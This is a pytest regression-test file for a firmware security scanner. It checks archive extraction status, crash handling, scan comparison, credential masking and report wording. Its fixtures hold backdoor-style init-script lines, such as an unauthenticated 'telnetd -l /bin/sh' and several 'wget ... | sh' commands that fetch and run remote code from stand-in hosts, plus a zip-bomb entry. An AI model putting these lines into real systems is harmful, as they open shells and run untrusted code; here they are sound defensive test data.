"""Regression tests for the defects confirmed by the 24 Dec 2026 independent review."""

from __future__ import annotations

import gzip
import io
import os
import struct
import tarfile
import zipfile
from pathlib import Path

import pytest
import yaml

from api import orchestrator
from api.database import ScanDatabase
from api.report_gen import render_html_report
from engine import backdoor, compare, extractor, secrets, vuln_scanner, yara_scanner
from engine.models import ExtractionResult
from engine.utils import mask_credentials
from tests.test_comparison import _make_scan_dict

REPO = Path(__file__).resolve().parent.parent
MOCK_ROOTFS = Path(__file__).parent / "fixtures" / "mock_rootfs"
TELNET = "telnet stream tcp nowait root /usr/sbin/telnetd telnetd\n"
TFTP = "tftp dgram udp wait root /usr/sbin/tftpd tftpd\n"


def _write(root: Path, files: dict[str, str | bytes]) -> Path:
    for d in ("etc", "bin", "usr/bin", "lib"):
        (root / d).mkdir(parents=True, exist_ok=True)
    for rel, content in files.items():
        path = root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(content if isinstance(content, bytes) else content.encode())
    return root


def _scan(tmp_path: Path, target: Path, name: str = "s1") -> dict:
    db = ScanDatabase(tmp_path / f"{name}.db")
    db.create_scan(name, target.name, "0" * 64, 1)
    orchestrator.run_scan_pipeline(name, target, db, extract_base_dir=tmp_path / "extracts")
    return db.get_scan(name, include_findings=True)


def _decision(scan: dict) -> str:
    return compare.compute_release_decision(scan)["decision"]


def _extraction(rootfs: Path) -> ExtractionResult:
    return extractor.extract(str(rootfs), str(rootfs.parent / "unused"))


# 1. Password-protected ZIP entries


def test_password_protected_zip_entry_makes_the_scan_partial(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(extractor, "command_exists", lambda *a, **k: False)
    archive = tmp_path / "fw.zip"
    with zipfile.ZipFile(archive, "w") as zf:
        zf.writestr("etc/passwd", "root:x:0:0:root:/root:/bin/false\n")
        zf.writestr("bin/sh", "x")
        zf.writestr("etc/inetd.conf", TELNET)
        zf.writestr("etc/shadow", "root::0:0:99999:7:::\n")

    # Set the "encrypted" flag bit on the shadow entry, in its local and central headers
    data = bytearray(archive.read_bytes())
    pos = data.find(b"etc/shadow")
    while pos >= 0:
        if data[pos - 30 : pos - 26] == b"PK\x03\x04":
            data[pos - 24] |= 1
        if data[pos - 46 : pos - 42] == b"PK\x01\x02":
            data[pos - 38] |= 1
        pos = data.find(b"etc/shadow", pos + 1)
    archive.write_bytes(data)

    scan = _scan(tmp_path, archive)
    assert scan["extraction_status"] == "partial"
    assert scan["status"] == "partial"
    assert _decision(scan) == "CANNOT DECIDE"
    assert any(f["type"] == "insecure_service" for f in scan["findings"])  # readable entries are still scanned


# 2. Crashed modules


def _boom(*args, **kwargs):
    raise RuntimeError("simulated crash")


@pytest.mark.parametrize(
    "targets",
    [
        [(orchestrator.backdoor, "scan")],
        [(orchestrator, "_build_components_and_sbom")],
        [
            (orchestrator.backdoor, "scan"),
            (orchestrator.secrets, "scan"),
            (orchestrator.yara_scanner, "scan"),
            (orchestrator.vuln_scanner, "scan"),
            (orchestrator.binary_analyzer, "analyze_firmware_binaries"),
        ],
    ],
    ids=["one_analyzer", "sbom", "all_analyzers"],
)
def test_crashed_module_never_gives_a_release_decision(tmp_path: Path, monkeypatch, targets) -> None:
    root = _write(tmp_path / "clean", {"etc/hostname": "router\n"})
    for module, attr in targets:
        monkeypatch.setattr(module, attr, _boom)
    scan = _scan(tmp_path, root)
    assert scan["risk_summary"]["assessment_status"] != "complete"
    assert scan["status"] in ("partial", "inconclusive")
    assert _decision(scan) == "CANNOT DECIDE"


def test_crashed_ml_triage_alone_does_not_block_the_assessment(tmp_path: Path, monkeypatch) -> None:
    root = _write(tmp_path / "clean", {"etc/hostname": "router\n"})
    monkeypatch.setattr(orchestrator.ml_triage, "triage_binaries", _boom)
    assert _scan(tmp_path, root)["status"] == "completed"


# 3. Damaged SquashFS unpacked only by a fallback tool


def _squashfs_image(prefix: bytes = b"") -> bytes:
    """A plausible SquashFS 4.0 superblock, optionally behind a vendor header."""
    block = bytearray(96)
    block[:4] = b"hsqs"
    struct.pack_into("<I", block, 12, 131072)
    struct.pack_into("<H", block, 22, 17)
    struct.pack_into("<HH", block, 28, 4, 0)
    return prefix + bytes(block) + b"\x00" * 4096


def _fake_tools(monkeypatch, squashfs_rc: int) -> None:
    def fake_run(cmd, timeout=120, **kwargs):
        if cmd[0] == "binwalk":
            out = Path(cmd[cmd.index("-C") + 1]) / "squashfs-root"
            _write(out, {"etc/passwd": "root:x:0:0:root:/root:/bin/false\n", "bin/sh": "x"})
            return 0, "", ""
        if cmd[0] in ("unsquashfs", "sasquatch"):
            if squashfs_rc == 0:
                _write(Path(cmd[cmd.index("-d") + 1]), {"etc/hostname": "r", "bin/sh": "x"})
            return squashfs_rc, "", "failed to read block"
        return 1, "", ""

    monkeypatch.setattr(extractor, "command_exists", lambda name: name in ("unsquashfs", "sasquatch", "binwalk"))
    monkeypatch.setattr(extractor, "run_cmd", fake_run)


@pytest.mark.parametrize("prefix", [b"", b"VENDORHDR" + b"\x11" * 55], ids=["bare", "vendor_wrapped"])
def test_damaged_squashfs_behind_fallback_tool_is_partial(tmp_path: Path, monkeypatch, prefix: bytes) -> None:
    _fake_tools(monkeypatch, squashfs_rc=1)
    image = tmp_path / "fw.bin"
    image.write_bytes(_squashfs_image(prefix))
    result = extractor.extract(str(image), str(tmp_path / "out"))
    assert result.status == "partial"


def test_intact_vendor_wrapped_squashfs_stays_extracted(tmp_path: Path, monkeypatch) -> None:
    _fake_tools(monkeypatch, squashfs_rc=0)
    image = tmp_path / "fw.bin"
    image.write_bytes(_squashfs_image(b"VENDORHDR" + b"\x11" * 55))
    result = extractor.extract(str(image), str(tmp_path / "out"))
    assert result.status == "extracted"
    assert not list((tmp_path / "out").glob("_verify_*"))


# 4. Comparison identity


def _finding(ftype: str, title: str, file: str = "/etc/inetd.conf", **extra) -> dict:
    return {"module": "backdoor_detector", "type": ftype, "severity": "high", "title": title, "file": file,
            "category": "service_configuration", **extra}


def test_second_finding_of_same_type_in_same_file_is_new() -> None:
    telnet = _finding("insecure_service", "Telnet daemon enabled in startup configuration")
    tftp = _finding("insecure_service", "Unauthenticated TFTP service enabled")
    res = compare.compare_scans(
        _make_scan_dict("k1", findings=[telnet]), _make_scan_dict("k2", findings=[telnet, tftp])
    )
    assert res["counts"]["new"] == 1
    assert res["counts"]["remaining"] == 1


def test_version_change_in_title_stays_the_same_finding() -> None:
    title = "Binaries linked against legacy library: libssl.so.{} (End-of-life OpenSSL 0.9.x/1.0.x shared library)"
    res = compare.compare_scans(
        _make_scan_dict("k3", findings=[_finding("legacy_shared_library", title.format("1.0.0"), "/usr/sbin/httpd")]),
        _make_scan_dict("k4", findings=[_finding("legacy_shared_library", title.format("1.0.2"), "/usr/sbin/httpd")]),
    )
    assert res["counts"] | {"new": 0, "resolved": 0, "remaining": 1} == res["counts"]


# 5. Credential masking


def test_backdoor_findings_never_expose_hashes_passwd_lines_or_passwords(tmp_path: Path) -> None:
    secrets_in_fixture = [
        "abJnggxhB/yWI",
        "$1$saltsalt$qjXMvbEw8oaL.CzflDtaK/",
        "saltsalt$abcdefghijklmnopFULLHASH",
        "SuperSecretPw1",
        "Quoted Pass 2",
        "UrlPass3",
    ]
    des, md5, sha, pw1, pw2, pw3 = secrets_in_fixture
    root = _write(
        tmp_path / "pw",
        {
            "etc/passwd": f"root:x:0:0:root:/root:/bin/sh\nadmin2:$6${sha}:0:0::/root:/bin/sh\n"
            f"support:{des}:500:500::/:/bin/sh\n",
            "etc/shadow": f"root:{des}:0:0:99999:7:::\nguest:{md5}:0:0:99999:7:::\n",
            "etc/init.d/S50telnet": f"telnetd -l /usr/sbin/login -u Alphanetworks:{pw1} -i br0 &\n",
            "etc/init.d/S60ftp": f'ftpd -u "admin:{pw2}" &\n',
            "etc/init.d/S99update": f"wget http://u:{pw3}@host.example/x.sh | sh\n",
        },
    )
    findings = backdoor.scan(_extraction(root))
    evidence = "\n".join(f.evidence for f in findings)
    for secret in (des, "qjXMvbEw", "abcdefghijklmnop", pw1, pw2, pw3):
        assert secret not in evidence
    assert "root:x:0:0" not in evidence
    assert "guest:$1$... (hash redacted)" in evidence
    assert "admin2:$6$... (hash redacted):0:0::/root:/bin/sh" in evidence
    assert "-u Alphanetworks:(redacted)" in evidence


# 6. Wording


def test_comparison_wording_does_not_claim_verification() -> None:
    res = compare.compare_scans(
        _make_scan_dict("w1", score=60, findings=[_finding("insecure_service", "Telnet")]),
        _make_scan_dict("w2", score=10),
    )
    text = " ".join(res["recommendations"])
    assert "were not detected in the updated firmware" in text
    assert "Verified" not in text
    template = (REPO / "reports" / "templates" / "comparison_report.html").read_text(encoding="utf-8")
    assert "Verified Fixed" not in template


# 7. Unreadable component versions


def test_unparseable_version_is_unconfirmed_not_resolved() -> None:
    cve = _finding("known_cve", "BusyBox issue", "/bin/busybox", cve="CVE-2018-20679",
                   metadata={"component": "busybox"})
    cve["module"] = "vuln_scanner"
    res = compare.compare_scans(
        _make_scan_dict("u1", findings=[cve]),
        _make_scan_dict("u2", components=[{"name": "busybox", "version": "git-abcdef"}]),
    )
    assert res["counts"]["unconfirmed"] == 1
    assert res["counts"]["resolved"] == 0


def test_zlib_without_version_stays_in_the_inventory(tmp_path: Path) -> None:
    root = _write(tmp_path / "z", {"lib/libz.so.1": b"\x7fELF" + b"\x00" * 90})
    components = vuln_scanner.fingerprint_components(_extraction(root))
    assert [(c.name, c.version) for c in components] == [("zlib", None)]


# 8. Debian epoch


def test_debian_epoch_does_not_hide_cves(tmp_path: Path) -> None:
    status = "Package: dnsmasq\nVersion: {}\nArchitecture: mips\n"
    found = []
    for i, version in enumerate(("2.73-1", "1:2.73-1")):
        root = _write(tmp_path / f"e{i}", {"var/lib/dpkg/status": status.format(version)})
        found.append(sorted(f.cve for f in vuln_scanner.scan(_extraction(root)) if f.cve))
    assert found[0] and found[0] == found[1]


# 9. Missing detection data


@pytest.mark.parametrize(
    ("module", "attr", "scanner"),
    [
        (yara_scanner, "DEFAULT_YARA_RULES_DIR", "yara_scanner"),
        (vuln_scanner, "DEFAULT_CVE_DB", "vuln_scanner"),
        (backdoor, "DEFAULT_RULES_PATH", "backdoor_detector"),
        (secrets, "DEFAULT_RULES_PATH", "secret_scanner"),
    ],
    ids=["yara", "cve_db", "backdoor_rules", "secret_rules"],
)
def test_missing_detection_data_is_a_module_error(tmp_path: Path, monkeypatch, module, attr, scanner) -> None:
    monkeypatch.setattr(module, attr, tmp_path / "missing")
    scan = _scan(tmp_path, MOCK_ROOTFS)
    assert scan["progress"][scanner] == "error"
    assert scan["status"] == "partial"


def test_one_broken_yara_file_is_a_module_error_but_keeps_other_hits(tmp_path: Path, monkeypatch) -> None:
    rules = tmp_path / "rules"
    rules.mkdir()
    (rules / "good.yar").write_text('rule marker { strings: $a = "FIRMSCOPE_MARK" condition: $a }\n')
    (rules / "bad.yar").write_text("rule broken {\n")
    monkeypatch.setattr(yara_scanner, "DEFAULT_YARA_RULES_DIR", rules)
    scan = _scan(tmp_path, _write(tmp_path / "y", {"etc/x": "FIRMSCOPE_MARK"}))
    assert scan["progress"]["yara_scanner"] == "error"
    assert any(f["module"] == "yara_scanner" for f in scan["findings"])
    assert scan["status"] == "partial"


# 10. HTML report of scans that did not complete


@pytest.mark.parametrize("status", ["failed", "cancelled", "partial", "inconclusive"])
def test_incomplete_scan_report_does_not_read_as_clean(status: str) -> None:
    scan = {"id": "r1", "filename": "fw.bin", "status": status, "findings": [], "file_count": 0}
    html = render_html_report(scan)
    assert "No security findings were detected" not in html
    assert "No immediate remediations required" not in html
    assert "This is not a clean result" in html


# 11 and 12. Compose file


def test_compose_ports_are_local_only_and_frontend_has_its_own_node_modules() -> None:
    compose = yaml.safe_load((REPO / "docker-compose.yml").read_text(encoding="utf-8"))
    services = compose["services"]
    for name in ("backend", "frontend"):
        assert all(port.startswith("127.0.0.1:") for port in services[name]["ports"])
    assert "frontend_node_modules:/app/node_modules" in services["frontend"]["volumes"]
    assert "frontend_node_modules" in compose["volumes"]
    assert "npm ci" in services["frontend"]["command"]


# Smaller fixes


def test_component_changes_report_the_component_type() -> None:
    res = compare.compare_scans(
        _make_scan_dict("t1"),
        _make_scan_dict("t2", components=[{"name": "openssl", "version": "3.0.1", "component_type": "library"}]),
    )
    assert res["component_changes"]["added"][0]["type"] == "library"


def test_finding_details_and_docker_context_use_the_right_names() -> None:
    table = (REPO / "frontend" / "src" / "components" / "FindingsTable.jsx").read_text(encoding="utf-8")
    assert "meta.detected_version" in table
    assert "**/.env" in (REPO / ".dockerignore").read_text(encoding="utf-8").split()


def test_pptp_linux_version_is_not_the_kernel():
    from engine.vuln_scanner import COMPONENT_PATTERNS

    kernel = next(p for name, p, _ in COMPONENT_PATTERNS if name == "linux_kernel")
    assert kernel.search("pptp-linux version 1.1.0") is None
    assert kernel.search("Linux version 2.6.22 (gcc version 4.2.4)").group(1) == "2.6.22"
    assert kernel.search("\x00Linux version 4.14.95").group(1) == "4.14.95"


# 5. Content that was left out never gives a release decision

BACKDOOR = "#!/bin/sh\ntelnetd -l /bin/sh\nwget http://203.0.113.9/x | sh\n"
CLEAN = {"etc/passwd": "root:x:0:0:root:/root:/bin/false\n", "bin/sh": "x"}


def _tar_bytes(files: dict[str, str | bytes], mode: str = "w") -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode=mode) as tf:
        for name, content in files.items():
            data = content if isinstance(content, bytes) else content.encode()
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def _cpio_bytes(files: dict[str, str]) -> bytes:
    out = b""
    for name, content in [*files.items(), ("TRAILER!!!", "")]:
        raw, data = name.encode() + b"\0", content.encode()
        fields = [0, 0o100644, 0, 0, 1, 0, len(data), 0, 0, 0, 0, len(raw), 0]
        head = b"070701" + b"".join(b"%08X" % f for f in fields) + raw
        out += head + b"\0" * (-len(head) % 4) + data + b"\0" * (-len(data) % 4)
    return out


@pytest.fixture
def no_tools(monkeypatch):
    monkeypatch.setattr(extractor, "command_exists", lambda *a, **k: False)


def test_zip_bomb_entry_before_the_backdoor_is_partial(tmp_path: Path, no_tools) -> None:
    archive = tmp_path / "fw.zip"
    with zipfile.ZipFile(archive, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, content in CLEAN.items():
            zf.writestr(name, content)
        zf.writestr("etc/zero.bin", b"\0" * (11 * 1024 * 1024))
        zf.writestr("etc/init.d/rcS", BACKDOOR)
    scan = _scan(tmp_path, archive)
    assert scan["status"] in ("partial", "inconclusive")
    assert _decision(scan) == "CANNOT DECIDE"


@pytest.mark.parametrize("limits", [{"max_file_count": 2}, {"max_extracted_bytes": 40}, {"max_file_size_bytes": 45}])
def test_reader_limits_are_kept_when_a_rootfs_was_found(tmp_path: Path, no_tools, limits) -> None:
    archive = tmp_path / "fw.tar"
    archive.write_bytes(_tar_bytes({**CLEAN, "etc/init.d/rcS": BACKDOOR}))
    result = extractor.extract(str(archive), str(tmp_path / "out"), limits=extractor.ExtractionLimits(**limits))
    assert result.status == "partial"


def test_complete_archives_stay_extracted_and_cut_ones_are_partial(tmp_path: Path, no_tools) -> None:
    files = {**CLEAN, "etc/init.d/rcS": BACKDOOR}
    tar, cpio = _tar_bytes(files), _cpio_bytes(files)
    damaged = bytearray(tar)
    damaged[2048 + 148 : 2048 + 156] = b"garbage!"  # checksum of the third header
    zipped = gzip.compress(cpio)
    cases = {
        "whole.tar": (tar, "extracted"),
        "whole.tar.gz": (_tar_bytes(files, "w:gz"), "extracted"),
        "whole.cpio": (cpio, "extracted"),
        "whole.cpio.gz": (zipped + b"vendor metadata", "extracted"),
        "cut.tar": (tar[:2048], "partial"),
        "damaged.tar": (bytes(damaged), "partial"),
        "cut.cpio": (cpio[: cpio.index(b"etc/init.d/rcS") - 110], "partial"),
    }
    got = {}
    for name, (data, _) in cases.items():
        image = tmp_path / name
        image.write_bytes(data)
        got[name] = str(extractor.extract(str(image), str(tmp_path / f"out-{name}")).status)
    assert got == {name: want for name, (_, want) in cases.items()}


def test_cut_gzip_stream_is_marked_incomplete(tmp_path: Path) -> None:
    source = tmp_path / "fw.gz"
    source.write_bytes(gzip.compress(bytes(range(256)) * 2000, compresslevel=0)[:200_000])
    budget = extractor._ExtractionBudget(limits=extractor.ExtractionLimits())
    assert extractor._safe_decompress_gzip_stream(source, tmp_path / "out", budget)
    assert "truncated" in budget.incomplete


def test_zip_that_only_a_fallback_tool_can_read_is_partial(tmp_path: Path, monkeypatch) -> None:
    _fake_tools(monkeypatch, squashfs_rc=1)
    archive = tmp_path / "fw.zip"
    with zipfile.ZipFile(archive, "w") as zf:
        zf.writestr("etc/init.d/rcS", BACKDOOR)
    raw = bytearray(archive.read_bytes())
    raw[8:10] = (97).to_bytes(2, "little")
    central = raw.index(b"PK\x01\x02")
    raw[central + 10 : central + 12] = (97).to_bytes(2, "little")
    archive.write_bytes(raw)
    assert extractor.extract(str(archive), str(tmp_path / "out")).status == "partial"


@pytest.mark.skipif(os.name == "nt", reason="POSIX file modes")
def test_mode_000_files_become_readable(tmp_path: Path) -> None:
    root = _write(tmp_path / "root", {**CLEAN, "etc/init.d/rcS": BACKDOOR})
    (root / "etc/init.d/rcS").chmod(0)
    (root / "etc/init.d").chmod(0)
    extractor._sanitize_extracted_tree(root, extractor._ExtractionBudget(limits=extractor.ExtractionLimits()))
    assert (root / "etc/init.d/rcS").stat().st_mode & 0o400
    assert (root / "etc/init.d").stat().st_mode & 0o700 == 0o700


def test_unfinished_binary_analysis_is_partial(tmp_path: Path, monkeypatch) -> None:
    real = orchestrator.binary_analyzer.analyze_firmware_binaries

    def capped(*args, **kwargs):
        findings, reports, aggregate = real(*args, **kwargs)
        return findings, reports, {**aggregate, "truncated": True, "truncation_reason": "Reached time budget"}

    monkeypatch.setattr(orchestrator.binary_analyzer, "analyze_firmware_binaries", capped)
    scan = _scan(tmp_path, _write(tmp_path / "fw", CLEAN))
    assert scan["status"] in ("partial", "inconclusive")
    assert _decision(scan) == "CANNOT DECIDE"


# 6. Passwords, interrupted scans and browser origins


@pytest.mark.parametrize(
    "command",
    ["wget --password=S3cretPw http://h/x | sh", "wget --ftp-password S3cretPw u", 'wget --http-password="S3cretPw a" u',
     "curl -u admin:S3cretPw http://h/x | sh", "curl ftp://u:S3cretPw@h/x | sh"],
)
def test_command_passwords_are_masked(command: str) -> None:
    masked = mask_credentials(command)
    assert "S3cretPw" not in masked and "redacted" in masked
    assert mask_credentials("wget --password=%s %s") == "wget --password=%s %s"


def test_yara_and_backdoor_evidence_never_show_command_passwords(tmp_path: Path) -> None:
    pytest.importorskip("yara")
    script = "#!/bin/sh\nwget --password=S3cretPw http://203.0.113.9/x | sh\ncurl -u a:S3cretPw http://203.0.113.9/x | sh\n"
    ext = _extraction(_write(tmp_path / "fw", {**CLEAN, "etc/init.d/rcS": script}))
    findings = yara_scanner.scan(ext) + backdoor.scan(ext)
    assert findings
    assert not [f.evidence for f in findings if "S3cretPw" in f.model_dump_json()]


def test_scans_interrupted_by_a_restart_are_failed(tmp_path: Path) -> None:
    db = ScanDatabase(tmp_path / "r.db")
    for scan_id, status in (("a", "extracting"), ("b", "completed"), ("c", "queued")):
        db.create_scan(scan_id, "fw.bin", "0" * 64, 1)
        db.update_scan(scan_id, status=status)
    assert sorted(db.fail_interrupted_scans()) == ["a", "c"]
    assert [db.get_scan(s)["status"] for s in "abc"] == ["failed", "completed", "failed"]


def test_other_websites_may_not_read_the_api() -> None:
    from fastapi.testclient import TestClient

    from api.main import app

    client = TestClient(app)
    assert "access-control-allow-origin" not in client.get("/api/health", headers={"Origin": "http://evil.example"}).headers
    ok = client.get("/api/health", headers={"Origin": "http://localhost:5173"})
    assert ok.headers["access-control-allow-origin"] == "http://localhost:5173"
